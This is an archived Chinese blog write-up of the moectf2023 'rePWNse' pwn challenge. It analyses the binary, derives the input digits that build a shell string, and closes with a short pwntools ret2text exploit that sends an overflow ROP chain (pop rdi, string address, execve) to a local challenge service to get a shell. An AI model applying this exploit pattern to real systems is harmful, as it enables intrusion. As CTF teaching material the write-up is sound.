---
title: moectf2023 - rePWNse
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/25/rePWNse
published_at: '2023-09-25'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:c1fa223672e50f312f7d82f1c255d66203169a25d063e505c7ae93bbe23d815e
---

> **原文标题**：moectf2023 - rePWNse
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/25/rePWNse>
> **发布日期**：2023-09-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`rePWNse`, NX on, PIE off, Canary off, RELRO full
ghidra分析为64位程序

## 解题思路

`makebinsh`函数中有一个字母表和待输入的7位数字，易知else子句都是随机字母，难以组成目标；
而if子句和判断语句之外的cat语句可以组成目标，故得到2个等式和5个方程，整理得输入后的数组：

| idx | 0 | 1 | 2 | 3 | 4 | 5 | 6 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| val | 1 | 9 | 1 | 9 | 8 | 1 | 0 |

~~这么臭的题还是不要罢~~

又发现存在`pop rdi; ret;` & `execve()`，回到了简单的ret2text

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 41053)
sh.sendline(b'1 9 1 9 8 1 0')
sh.recvuntil(b'is:') # skip
shstrAddr = int(sh.recvline()[2:9], 16)
popRdiAddr = 0x0040168e
execveAddr = 0x00401296
sh.sendline(b'0'*0x48 + p64(popRdiAddr) + p64(shstrAddr) + p64(execveAddr))
sh.interactive()
```

Done.
